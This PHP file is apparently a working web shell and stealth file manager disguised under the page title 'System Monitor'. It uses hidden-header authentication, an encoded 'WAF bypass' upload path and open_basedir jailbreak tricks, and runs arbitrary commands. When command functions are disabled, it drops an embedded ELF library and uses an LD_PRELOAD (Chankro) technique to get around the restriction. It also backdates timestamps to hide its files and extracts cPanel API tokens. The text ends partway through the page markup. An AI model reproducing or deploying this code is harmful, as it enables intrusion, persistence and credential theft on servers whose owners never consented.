<?php
/**
 * STEALTH FILE MANAGER & SHELL (V65 HYBRID)
 * Features: WAF Bypass, Open_basedir Jailbreak, Chankro RCE Fallback, File Manager
 */

// 1. STEALTH & CONFIG
error_reporting(0);
@ini_set('display_errors', 0);
@set_time_limit(0);
if (session_id() == '') { @session_start(); }

$KEY = 'bakawolf'; 
$h_cmd = 'HTTP_X_CMD';
$h_enc = 'HTTP_X_ENCODE';

// 2. WAF BYPASS ENGINE
function waf_decode($input) {
    if (!$input) return '';
    $key = "xshikata"; 
    $dec1 = base64_decode($input);
    if (!$dec1) return '';
    $unxor = "";
    for($i = 0; $i < strlen($dec1); $i++) {
        $unxor .= $dec1[$i] ^ $key[$i % strlen($key)];
    }
    return base64_decode($unxor);
}

function shm_auth() {
    global $KEY;
    if (!empty($_SESSION['shm_ok'])) return true;
    if (isset($_SERVER['HTTP_X_AUTH'])) {
        if (function_exists('hash_equals')) {
            if (hash_equals($KEY, $_SERVER['HTTP_X_AUTH'])) { $_SESSION['shm_ok'] = 1; return true; }
        } else {
            if ($KEY === $_SERVER['HTTP_X_AUTH']) { $_SESSION['shm_ok'] = 1; return true; }
        }
    }
    return false;
}

// 3. V65 JAILBREAK & FILE OPERATIONS
function x_jailbreak($file) {
    $methods = ['shell_exec', 'exec', 'passthru', 'system', 'popen', 'proc_open'];
    $binaries = ['cat', 'head -n 10000', 'tail -n 10000', 'more', 'less', 'awk "{print}"', 'sed -n "p"', 'tac', 'nl', 'dd status=none'];
    $disabled_raw = ini_get('disable_functions');
    $disabled = ($disabled_raw) ? array_map('trim', explode(',', $disabled_raw)) : [];

    foreach ($methods as $method) {
        if (function_exists($method) && !in_array($method, $disabled)) {
            foreach ($binaries as $bin) {
                $cmd = $bin . " " . escapeshellarg($file);
                $out = "";
                if ($method === 'shell_exec') { $out = @shell_exec($cmd); }
                elseif ($method === 'exec') { $o = []; @exec($cmd, $o); $out = implode("\n", $o); }
                elseif ($method === 'passthru') { ob_start(); @passthru($cmd); $out = ob_get_clean(); }
                elseif ($method === 'system') { ob_start(); @system($cmd); $out = ob_get_clean(); }
                elseif ($method === 'popen') { $fp = @popen($cmd, 'r'); if ($fp) { while(!feof($fp)) $out .= fread($fp, 1024); pclose($fp); } }
                elseif ($method === 'proc_open') {
                    $desc = [1 => ['pipe', 'w'], 2 => ['pipe', 'w']]; 
                    $p = @proc_open($cmd, $desc, $pipes);
                    if (is_resource($p)) { $out = stream_get_contents($pipes[1]); fclose($pipes[1]); fclose($pipes[2]); proc_close($p); }
                }
                if (!empty($out)) return $out;
            }
        }
    }

    if (function_exists('symlink') && is_writable(getcwd())) {
        $link = 'sfm_lnk_' . rand(1000,9999);
        @symlink($file, $link);
        if (file_exists($link)) { $content = @file_get_contents($link); @unlink($link); if ($content) return $content; }
    }

    if (function_exists('ini_set') && function_exists('chdir') && function_exists('mkdir')) {
        $old_cwd = getcwd();
        $jb_dir = "sfm_jb_" . rand(1000,9999);
        if (@mkdir($jb_dir)) {
            @chdir($jb_dir);
            @ini_set('open_basedir', '..');
            for ($i = 0; $i < 15; $i++) { @chdir('..'); @ini_set('open_basedir', '..'); }
            @chdir('/'); @ini_set('open_basedir', '/');
            $content = @file_get_contents($file);
            @chdir($old_cwd); @rmdir($jb_dir);
            if ($content) return $content;
        }
    }
    return false;
}

function x_read($path) {
    $jb = x_jailbreak($path);
    if (!empty($jb)) return $jb;
    if (is_readable($path)) return @file_get_contents($path);
    return false;
}

function x_robust_write($path, $data, $lock_mode = false) {
    if (file_exists($path)) { @chmod($path, 0644); }
    $fp = @fopen($path, 'c+'); 
    if ($fp) {
        if (@flock($fp, LOCK_EX)) { @ftruncate($fp, 0); @fwrite($fp, $data); @fflush($fp); @flock($fp, LOCK_UN); }
        else { @file_put_contents($path, $data); }
        @fclose($fp);
    } else {
        if(file_exists($path)) @unlink($path);
        @file_put_contents($path, $data);
    }
    clearstatcache();
    if (filesize($path) == 0 && strlen($data) > 0) { @unlink($path); @file_put_contents($path, $data); }
    @touch($path, time() - 34560000); 
    if ($lock_mode) { @chmod($path, 0444); }
    return file_exists($path);
}

function force_delete($target) {
    if (is_file($target)) return @unlink($target);
    if (is_dir($target)) {
        $files = array_diff(scandir($target), array('.','..'));
        foreach ($files as $file) force_delete("$target/$file");
        $try = rmdir($target); if ($try) return true;
        if (function_exists('shell_exec')) { @shell_exec("rm -rf " . escapeshellarg($target)); return !file_exists($target); }
        return false;
    }
}

// 4. API ROUTER
if (isset($_SERVER['HTTP_X_ACTION'])) {
    if (!shm_auth()) { header('HTTP/1.1 403 Forbidden'); exit; }
    
    $action = $_SERVER['HTTP_X_ACTION'];
    $path = isset($_SERVER['HTTP_X_PATH']) ? base64_decode($_SERVER['HTTP_X_PATH']) : '';
    $path = str_replace('\\', '/', $path);
    if ($path === '__HOME__' || $path === '') $path = getcwd();
    if (strlen($path) > 1) $path = rtrim($path, '/');
    if(is_dir($path)) @chdir($path); elseif(is_file($path)) @chdir(dirname($path));

    if ($action === 'list') {
        if (!is_dir($path)) $path = getcwd();
        $items = @scandir($path);
        if ($items === false) { echo json_encode(['path' => $path, 'items' => []]); exit; }
        $dirs = []; $files = [];
        foreach ($items as $i) {
            if ($i == '.' || $i == '..') continue;
            $p = $path . '/' . $i; $isDir = is_dir($p);
            $item = ['name'=>$i, 'type'=>$isDir?'dir':'file', 'size'=>$isDir?'-':round(@filesize($p)/1024, 2).' KB', 'perm'=>substr(sprintf('%o', @fileperms($p)),-4), 'write'=>is_writable($p), 'date'=>date("Y-m-d H:i", @filemtime($p))];
            if ($isDir) $dirs[] = $item; else $files[] = $item;
        }
        usort($dirs, function($a, $b) { return strcasecmp($a['name'], $b['name']); });
        usort($files, function($a, $b) { return strcasecmp($a['name'], $b['name']); });
        echo json_encode(['path' => $path, 'items' => array_merge($dirs, $files)]);
        exit;
    }

    if ($action === 'read') { 
        $c = x_read($path);
        echo $c ? $c : "Err: Unreadable (Try Jailbreak/Shell)";
        exit; 
    }
    
    if ($action === 'save' || $action === 'upload') { 
        $input = file_get_contents("php://input"); 
        if (isset($_SERVER[$h_enc])) {
            if ($_SERVER[$h_enc] === 'b64') $input = base64_decode($input);
            elseif ($_SERVER[$h_enc] === 'waf_bypass') $input = waf_decode($input);
        }
        if (empty($input)) { echo "Err: Empty payload"; exit; }
        echo x_robust_write($path, $input, true) ? "Success" : "Err: Write failed"; 
        exit; 
    }

    if ($action === 'delete') { echo force_delete($path) ? "Deleted" : "Fail delete"; exit; }
    if ($action === 'rename') { $n = base64_decode($_SERVER['HTTP_X_DATA']); if($n) echo rename($path, dirname($path).'/'.$n) ? "Renamed" : "Fail"; exit; }
    if ($action === 'chmod') { $m = $_SERVER['HTTP_X_DATA']; if($m) echo chmod($path, octdec($m)) ? "Chmod OK" : "Fail"; exit; }
    
    // --- V65 BYPASS CMD (HYBRID /TMP STRATEGY + CHANKRO) ---
    if ($action === 'cmd') {
        $cmd_raw = isset($_SERVER[$h_cmd]) ? base64_decode($_SERVER[$h_cmd]) : 'whoami'; 
        $is_uapi_token = (stripos($cmd_raw, 'uapi') !== false && stripos($cmd_raw, 'Tokens') !== false);

        $cmd = "export PATH=/bin:/usr/bin:/usr/local/bin:/sbin:/usr/sbin; " . $cmd_raw;
        $cmd_exec = $cmd . " 2>&1";
        $out = ""; 

        $try_run = function($method, $c) {
            if (!function_exists($method)) return false;
            $o = "";
            if ($method == 'shell_exec') $o = @shell_exec($c);
            elseif ($method == 'passthru') { ob_start(); @passthru($c); $o = ob_get_clean(); }
            elseif ($method == 'system') { ob_start(); @system($c); $o = ob_get_clean(); }
            elseif ($method == 'exec') { @exec($c, $arr); $o = implode("\n", $arr); }
            elseif ($method == 'popen') { $h = @popen($c, 'r'); if($h) { while(!feof($h)) $o .= fread($h, 1024); pclose($h); } }
            elseif ($method == 'proc_open') {
                $d = [0=>["pipe","r"],1=>["pipe","w"],2=>["pipe","w"]];
                $p = @proc_open($c, $d, $pipes);
                if (is_resource($p)) {
                    $o = stream_get_contents($pipes[1]) . stream_get_contents($pipes[2]); 
                    fclose($pipes[1]); fclose($pipes[2]); proc_close($p);
                }
            }
            return $o;
        };

        if (!$is_uapi_token) {
            $methods = ['shell_exec', 'passthru', 'proc_open', 'system'];
            foreach ($methods as $m) {
                if ($d = ini_get('disable_functions')) { if (stripos($d, $m) !== false) continue; }
                $res = $try_run($m, $cmd_exec);
                if (stripos($res, 'Cannot allocate') !== false || stripos($res, 'fork') !== false) continue;
                if (!empty($res)) { $out = $res; break; }
            }
        }

        if (empty($out) || $is_uapi_token) {
            $hook = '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BwAAAAwAAAAAAAAAAAAAAEiD7AhIiwW9CCAASIXAdAL/0EiDxAjDAP810gggAP8l1AggAA8fQAD/JdIIIABoAAAAAOng/////yXKCCAAaAEAAADp0P////8lwgggAGgCAAAA6cD/////JboIIABoAwAAAOmw/////yWyCCAAaAQAAADpoP////8lqgggAGgFAAAA6ZD/////JaIIIABoBgAAAOmA/////yWaCCAAaAcAAADpcP////8lkgggAGgIAAAA6WD/////JSIIIABmkAAAAAAAAAAASI09gQggAEiNBYEIIABVSCn4SInlSIP4DnYVSIsF1gcgAEiFwHQJXf/gZg8fRAAAXcMPH0AAZi4PH4QAAAAAAEiNPUEIIABIjTU6CCAAVUgp/kiJ5UjB/gNIifBIweg/SAHGSNH+dBhIiwWhByAASIXAdAxd/+BmDx+EAAAAAABdww8fQABmLg8fhAAAAAAAgD3xByAAAHUnSIM9dwcgAABVSInldAxIiz3SByAA6D3////oSP///13GBcgHIAAB88MPH0AAZi4PH4QAAAAAAEiNPVkFIABIgz8AdQvpXv///2YPH0QAAEiLBRkHIABIhcB06VVIieX/0F3pQP///1VIieVIjT16AAAA6FD+//++/wEAAEiJx+iT/v//SI09YQAAAOg3/v//SInH6E/+//+QXcNVSInlvgEAAAC/AQAAAOhZ/v//6JT+//+FwHQKvwAAAADodv7//5Bdw1VIieVIjT0lAAAA6FP+///o/v3//+gZ/v//kF3DAABIg+wISIPECMNDSEFOS1JPAExEX1BSRUxPQUQAARsDOzQAAAAFAAAAuP3//1AAAABY/v//eAAAAGj///+QAAAAnP///7AAAADF////0AAAAAAAAAAUAAAAAAAAAAF6UgABeBABGwwHCJABAAAkAAAAHAAAAGD9//+gAAAAAA4QRg4YSg8LdwiAAD8aOyozJCIAAAAAFAAAAEQAAADY/f//CAAAAAAAAAAAAAAAHAAAAFwAAADQ/v//NAAAAABBDhCGAkMNBm8MBwgAAAAcAAAAfAAAAOT+//8pAAAAAEEOEIYCQw0GZAwHCAAAABwAAACcAAAA7f7//x0AAAAAQQ4QhgJDDQZYDAcIAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAsAgAAAAAAAAAAAAAAAAAAHAIAAAAAAAAAAAAAAAAAAABAAAAAAAAALsAAAAAAAAADAAAAAAAAAAYBwAAAAAAAA0AAAAAAAAAXAkAAAAAAAAZAAAAAAAAAPgNIAAAAAAAGwAAAAAAAAAQAAAAAAAAABoAAAAAAAAACA4gAAAAAAAcAAAAAAAAAAgAAAAAAAAA9f7/bwAAAADwAQAAAAAAAAUAAAAAAAAAMAQAAAAAAAAGAAAAAAAAADgCAAAAAAAACgAAAAAAAADpAAAAAAAAAAsAAAAAAAAAGAAAAAAAAAADAAAAAAAAAAAQIAAAAAAAAgAAAAAAAADYAAAAAAAAABQAAAAAAAAABwAAAAAAAAAXAAAAAAAAAEAGAAAAAAAABwAAAAAAAABoBQAAAAAAAAgAAAAAAAAA2AAAAAAAAAAJAAAAAAAAABgAAAAAAAAA/v//bwAAAABIBQAAAAAAAP///28AAAAAAQAAAAAAAADw//9vAAAAABoFAAAAAAAA+f//bwAAAAADAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABgOIAAAAAAAAAAAAAAAAAAAAAAAAAAAAEYHAAAAAAAAVgcAAAAAAABmBwAAAAAAAHYHAAAAAAAAhgcAAAAAAACWBwAAAAAAAKYHAAAAAAAAtgcAAAAAAADGBwAAAAAAAGAQIAAAAAAR0NDOiAoRGViaWhuIDYuMy4wLTE4K2RlYjllMSkgNi4zLjAgMjAxNzA1MTYAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAMAAQDIAQAAAAAAAAAAAAAAAAAAAAAAAAMAAgDwAQAAAAAAAAAAAAAAAAAAAAAAAAMAAwA4AgAAAAAAAAAAAAAAAAAAAAAAAAMABAAwBAAAAAAAAAAAAAAAAAAAAAAAAAMABQAaBQAAAAAAAAAAAAAAAAAAAAAAAAMABgBIBQAAAAAAAAAAAAAAAAAAAAAAAAMABwBoBQAAAAAAAAAAAAAAAAAAAAAAAAMACABABgAAAAAAAAAAAAAAAAAAAAAAAAMACQAYBwAAAAAAAAAAAAAAAAAAAAAAAAMACgAwBwAAAAAAAAAAAAAAAAAAAAAAAAMACwDQBwAAAAAAAAAAAAAAAAAAAAAAAAMADADgBwAAAAAAAAAAAAAAAAAAAAAAAAMADQBcCQAAAAAAAAAAAAAAAAAAAAAAAAMADgBlCQAAAAAAAAAAAAAAAAAAAAAAAAMADwB4CQAAAAAAAAAAAAAAAAAAAAAAAAMAEACwCQAAAAAAAAAAAAAAAAAAAAAAAAMAEQD4DSAAAAAAAAAAAAAAAAAAAAAAAAMAEgAIDiAAAAAAAAAAAAAAAAAAAAAAAAMAEwAQDiAAAAAAAAAAAAAAAAAAAAAAAAMAFAAYDiAAAAAAAAAAAAAAAAAAAAAAAAMAFQDYDyAAAAAAAAAAAAAAAAAAAAAAAAMAFgAAECAAAAAAAAAAAAAAAAAAAAAAAAMAFwBgECAAAAAAAAAAAAAAAAAAAAAAAAMAGABoECAAAAAAAAAAAAAAAAAAAAAAAAMAGQAAAAAAAAAAAAAAAAAAAAAAAQAAAAQA8f8AAAAAAAAAAAAAAAAAAAAADAAAAAEAEwAQDiAAAAAAAAAAAAAAAAAAGQAAAAIADADgBwAAAAAAAAAAAAAAAAAAGwAAAAIADAAgCAAAAAAAAAAAAAAAAAAALgAAAAIADABwCAAAAAAAAAAAAAAAAAAARAAAAAEAGABoECAAAAAAAAEAAAAAAAAAUwAAAAEAEgAIDiAAAAAAAAAAAAAAAAAAegAAAAIADACwCAAAAAAAAAAAAAAAAAAAhgAAAAEAEQD4DSAAAAAAAAAAAAAAAAAApQAAAAQA8f8AAAAAAAAAAAAAAAAAAAAAAQAAAAQA8f8AAAAAAAAAAAAAAAAAAAAArAAAAAEAEABoCgAAAAAAAAAAAAAAAAAAugAAAAEAEwAQDiAAAAAAAAAAAAAAAAAAAAAAAAQA8f8AAAAAAAAAAAAAAAAAAAAAxgAAAAEAFwBgECAAAAAAAAAAAAAAAAAA0wAAAAEAFAAYDiAAAAAAAAAAAAAAAAAA3AAAAAAADwB4CQAAAAAAAAAAAAAAAAAA7wAAAAEAFwBoECAAAAAAAAAAAAAAAAAA+wAAAAEAFgAAECAAAAAAAAAAAAAAAAAAEQEAABIAAAAAAAAAAAAAAAAAAAAAAAAAJQEAACAAAAAAAAAAAAAAAAAAAAAAAAAAQQEAABAAFwBoECAAAAAAAAAAAAAAAAAASAEAABIADAAUCQAAAAAAACkAAAAAAAAAUgEAABIADQBcCQAAAAAAAAAAAAAAAAAAWAEAABIAAAAAAAAAAAAAAAAAAAAAAAAAbAEAABIADADgCAAAAAAAADQAAAAAAAAAcAEAABIAAAAAAAAAAAAAAAAAAAAAAAAAhAEAACAAAAAAAAAAAAAAAAAAAAAAAAAAkwEAABIADAA9CQAAAAAAAB0AAAAAAAAAnQEAABAAGABwECAAAAAAAAAAAAAAAAAAogEAABAAGABoECAAAAAAAAAAAAAAAAAArgEAABIAAAAAAAAAAAAAAAAAAAAAAAAAwQEAACAAAAAAAAAAAAAAAAAAAAAAAAAA1QEAABIAAAAAAAAAAAAAAAAAAAAAAAAA6wEAABIAAAAAAAAAAAAAAAAAAAAAAAAA/QEAACAAAAAAAAAAAAAAAAAAAAAAAAAAFwIAACIAAAAAAAAAAAAAAAAAAAAAAAAAMwIAABIACQAYBwAAAAAAAAAAAAAAAAAAOQIAABIAAAAAAAAAAAAAAAAAAAAAAAAAAGNydHN0dWZmLmMAX19KQ1JfTElTVF9fAGRlcmVnaXN0ZXJfdG1fY2xvbmVzAF9fZG9fZ2xvYmFsX2R0b3JzX2F1eABjb21wbGV0ZWQuNjk3MgBfX2RvX2dsb2JhbF9kdG9yc19hdXhfZmluaV9hcnJheV9lbnRyeQBmcmFtZV9kdW1deQBfX2ZyYW1lX2R1bW15X2luaXRfYXJyYXlfZW50cnkAaG9vay5jAF9fRlJBTUVfRU5EX18AX19KQ1JfRU5EX18AX19kc29faGFuZGxlAF9EWU5BTUlDAF9fR05VX0VIX0ZSQU1FX0hEUgBfX1MzX0VORF9fAF9HTE9CQUxfT0ZGU0VUX1RBQkxFXwBnZXRlbnZAQEdMSUJDXzIuMi41AF9JVE1fZGVyZWdpc3RlclRNQ2xvbmVUYWJsZQBfZWRhdGEAZGFlbW9uaXplAF9maW5pAHN5c3RlbUBAR0xJQkNfMi4yLjUAcHduAHNpZ25hbEBAR0xJQkNfMi4yLjUAX19nbW9uX3N0YXJ0X18AcHJlbG9hZG1lAF9lbmQAX19ic3Nfc3RhcnQAY2htb2RAQEdMSUJDXzIuMi41AF9Kdl9SZWdpc3RlckNsYXNzZXMAdW5zZXRlbnZAQEdMSUJBQ18yLjIuNQBfZXhpdEBAR0xJQkNfMi4yLjUAX0lUTV9yZWdpc3RlclRNQ2xvbmVUYWJsZQBfX2N4YV9maW5hbGl6ZUBAR0xJQkNfMi4yLjUAX2luaXQAZm9ya0BAR0xJQkNfMi4yLjUAAA==';

            $so_file = $path . '/chankro.so';
            $socket_file = $path . '/acpid.socket';
            $out_file = $is_uapi_token ? '/tmp/sfm_out_' . time() . '.txt' : $path . '/chankro_out.txt';
            
            @unlink($so_file); @unlink($socket_file); @unlink($out_file);

            $safe_cmd = "export PATH=/bin:/usr/bin:/usr/local/bin:/sbin:/usr/sbin; env -u LD_PRELOAD -u CHANKRO " . $cmd_raw;
            $full_command = "($safe_cmd) > $out_file 2>&1";
            $meterpreter = base64_encode($full_command);
            
            file_put_contents($so_file, base64_decode($hook));
            file_put_contents($socket_file, base64_decode($meterpreter));
            
            putenv('CHANKRO=' . $socket_file);
            putenv('LD_PRELOAD=' . $so_file);

            if (function_exists('mail')) { @mail('a','a','a','a'); } 
            elseif (function_exists('mb_send_mail')) { @mb_send_mail('a','a','a','a'); } 
            elseif (function_exists('error_log')) { @error_log('a', 1, 'a'); } 
            elseif (function_exists('imap_mail')) { @imap_mail('a','a','a'); }

            sleep($is_uapi_token ? 5 : 2);

            if (file_exists($out_file)) {
                $raw_out = file_get_contents($out_file);
                if ($is_uapi_token) {
                    if (preg_match('/token:\s*(\S+)/i', $raw_out, $m)) { $out = "SUCCESS TOKEN:\n" . $m[1]; }
                    elseif (stripos($raw_out, 'You do not have the feature') !== false) { $out = "FAILED: Feature 'apitokens' disabled by host."; }
                    else { $clean = preg_replace('/^ERROR: ld\.so:.*$/m', '', $raw_out); $out = trim($clean); if(empty($out)) $out = "UAPI Executed but no token found (Raw):\n" . substr($raw_out, 0, 500); }
                } else {
                    $clean = preg_replace('/^ERROR: ld\.so:.*$/m', '', $raw_out);
                    $out = trim($clean);
                }
                if (empty($out) && !empty($raw_out)) $out = $raw_out;
            } else {
                $out = "[Chankro Failed: Output file not created at $out_file]";
            }
            @unlink($so_file); @unlink($socket_file); 
            if($is_uapi_token) @unlink($out_file);
        }

        if (empty($out) || strlen(trim($out)) === 0) { $out = "[No Output Produced]"; }
        echo $out; exit;
    }
}
?>
<!DOCTYPE html>
<html lang="en" data-bs-theme="dark">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>System Monitor</title>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/ace/1.32.7/ace.js"></script>
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
    <link href="https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;700&display=swap" rel="stylesheet">
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
    <style>
        :root { --bg: #131314; --card: #1e1f20; --border: #333; --text: #e3e3e3; --accent: #8ab4f8; --success: #81c995; --danger: #f28b82; }
        body { background-color: var(--bg); color: var(--text); font-family: system-ui, -apple-system, sans-serif; font-size: 0.9rem; padding-bottom: 60px; }
        .navbar { background-color: var(--bg); border-bottom: 1px solid var(--border); height: 60px; }
        .path-wrapper { margin-top: 80px; margin-bottom: 20px; }
        .sys-info-box { background: #18191a; border: 1px solid var(--border); border-radius: 12px; padding: 15px; margin-bottom: 15px; font-family: 'JetBrains Mono', monospace; font-size: 0.75rem; }
        .path-bar { background: var(--card); border: 1px solid var(--border); border-radius: 12px; padding: 10px 20px; display: flex; align-items: center; }
        #path-txt { font-family: 'JetBrains Mono'; color: var(--accent); white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }
        .table { --bs-table-bg: transparent; color: var(--text); margin: 0; }
        .table thead th { background: var(--card); border-bottom: 1px solid var(--border); padding: 15px; font-size: 0.75rem; text-transform: uppercase; }
        .table tbody td { border-bottom: 1px solid var(--border); padding: 10px 15px; vertical-align: middle; }
        .table-hover tbody tr:hover { background-color: #2d2e30; }
        .icon-dir { color: #fdd663; margin-right: 10px; }
        .icon-file { color: var(--accent); margin-right: 10px; }
        .text-folder { color: #fff; text-decoration: none; cursor: pointer; }
        .text-file { color: #b0b0b0; text-decoration: none; cursor: pointer; }
        .badge-perm { font-family: 'JetBrains Mono'; padding: 4px 8px; border-radius: 4px; font-size: 0.75rem; border: 1px solid var(--border); background: #000; cursor: pointer; }
        .writable { color: var(--success); border-color: var(--success); }
        .readonly { color: var(--danger); border-color: var(--danger); }
        .action-btn { width: 32px; height: 32px; border-radius: 6px; border: none; background: transparent; color: #888; }
        .action-btn:hover { background: #333; color: #fff; }
        #editor-container { width: 100%; height: 75vh; border-radius: 0 0 12px 12px; }
        #term-panel { background: #000; border: 1px solid var(--border); border-radius: 12px; margin-bottom: 20px; display: none; }
        .term-body { height: 200px; overflow-y: auto; padding: 15px; font-family: 'JetBrains Mono'; font-size: 13px; color: #ddd; }
        .term-input { display: flex; border-top: 1px solid #222; padding: 10px; background: #0a0a0a; }
        .term-input input { background: transparent; border: none; color: #ce9178; width: 100%; outline: none; font-family: 'JetBrains Mono'; }
    </style>
</head>
<body>

<nav class="navbar fixed-top">
    <div class="container-fluid">
